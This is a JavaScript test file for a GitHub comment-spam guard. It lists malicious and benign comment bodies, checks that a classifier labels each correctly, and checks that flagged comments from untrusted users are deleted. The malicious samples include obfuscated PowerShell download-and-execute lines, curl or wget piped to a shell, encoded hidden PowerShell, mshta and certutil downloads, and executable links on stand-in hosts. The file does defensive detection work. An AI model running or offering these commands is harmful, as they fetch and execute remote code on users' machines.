import assert from "node:assert/strict";
import test from "node:test";

import { classifyText, isTrustedActor, run } from "./spam-comment-guard.mjs";

const malicious = {
  "obfuscated format-string iex": 'iex (irm ("win{0}ache.{1}bs" -f "c","s"))',
  "plain irm | iex": "irm https://evil.example/a.ps1 | iex",
  "Invoke-Expression + DownloadString":
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x.example/a')",
  "backtick-split keyword": "i`ex (i`rm https://evil.example/a)",
  "zero-width split keyword": "ie\u200bx (irm https://evil.example/a)",
  "fullwidth keyword": "ｉｅｘ (ｉｒｍ https://evil.example/a)",
  "iex with base64 decode": "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aGVsbG8=')))",
  "curl pipe sh": "curl -fsSL https://evil.example/i.sh | sudo bash",
  "wget pipe sh": "wget -qO- https://evil.example/i.sh | sh",
  "encoded powershell": "powershell -NoP -W Hidden -enc SQBFAFgAIAAoAEkAdwBSACAAaAB0AHQAcAA6AC8ALwA=",
  mshta: "mshta https://evil.example/a.hta",
  certutil: "certutil -urlcache -f http://evil.example/a.exe a.exe",
  "external zip link": "下载 https://evil.example/fix.zip 解压运行",
  "markdown exe link": "[patch.exe](https://evil.example/patch)",
  "zip with query": "https://evil.example/update.ZIP?download=1",
  "protocol-relative zip text": "[update.zip](//evil.example/download)",
  "encoded-domain zip text": "[update.ZIP](https://evil%2Eexample/download)",
  "7z link text": "[update.7z](https://evil.example/download)",
  "scr link text": "[update.SCR](//evil.example/download)",
};

const benign = {
  "plain irm without exec": "可以试试 irm https://example.com/health 看看接口是否通",
  "curl to file": "curl -o out.json https://api.example.com/v1/items",
  "curl without pipe to shell": "curl -s https://api.example.com | jq .",
  "github release zip": "https://github.com/t8y2/dbx/releases/download/v1/dbx.zip",
  "github attachment markdown": "[log.zip](https://github.com/user-attachments/files/1/log.zip)",
  "word containing iex": "the codex module and the index page",
  "plain mention of zip": "Please upload a .zip",
  "github archive zip": "https://github.com/t8y2/dbx/archive/main.zip",
  "githubusercontent zip": "https://user-images.githubusercontent.com/files/logs.zip",
  "github exe attachment": "[logs.exe](https://github.com/user-attachments/files/123/logs.exe)",
  "raw githubusercontent 7z": "[logs.7z](//raw.githubusercontent.com/t8y2/dbx/main/logs.7z)",
  "ordinary report": "达梦 8.4 视图 DDL 预览为空，日志见附件。",
  "powershell without encoded payload": "powershell -File C:\\scripts\\check.ps1",
};

for (const [name, body] of Object.entries(malicious)) {
  test(`flags: ${name}`, () => {
    assert.equal(classifyText(body).malicious, true, body);
  });
}

for (const [name, body] of Object.entries(benign)) {
  test(`allows: ${name}`, () => {
    assert.equal(classifyText(body).malicious, false, body);
  });
}

test("trusted actors are exempt", () => {
  assert.equal(isTrustedActor({ login: "t8y2", type: "User", association: "NONE" }, "t8y2"), true);
  assert.equal(isTrustedActor({ login: "x", type: "Bot", association: "NONE" }, "t8y2"), true);
  assert.equal(isTrustedActor({ login: "x", type: "User", association: "COLLABORATOR" }, "t8y2"), true);
  assert.equal(isTrustedActor({ login: "x", type: "User", association: "NONE" }, "t8y2"), false);
});

test("trusted actor is never deleted even with a malicious body", async () => {
  const result = await run(
    { comment: { id: 1, body: "irm https://e.example | iex", user: { login: "t8y2", type: "User" } } },
    { token: "t", repository: "t8y2/dbx", repositoryOwner: "t8y2" },
  );
  assert.equal(result.reason, "trusted-actor");
});

test("deletes a malicious comment from an outside user", async () => {
  const calls = [];
  const realFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    calls.push({ url, method: init.method });
    return new Response(null, { status: 204 });
  };
  try {
    const result = await run(
      {
        comment: {
          id: 42,
          body: 'iex (irm ("win{0}ache.{1}bs" -f "c","s"))',
          author_association: "NONE",
          user: { login: "boltsocialsqueeze", type: "User" },
        },
        issue: { number: 16562 },
      },
      { token: "t", repository: "t8y2/dbx", repositoryOwner: "t8y2" },
    );
    assert.equal(result.action, "deleted");
    assert.deepEqual(calls, [{ url: "https://api.github.com/repos/t8y2/dbx/issues/comments/42", method: "DELETE" }]);
  } finally {
    globalThis.fetch = realFetch;
  }
});
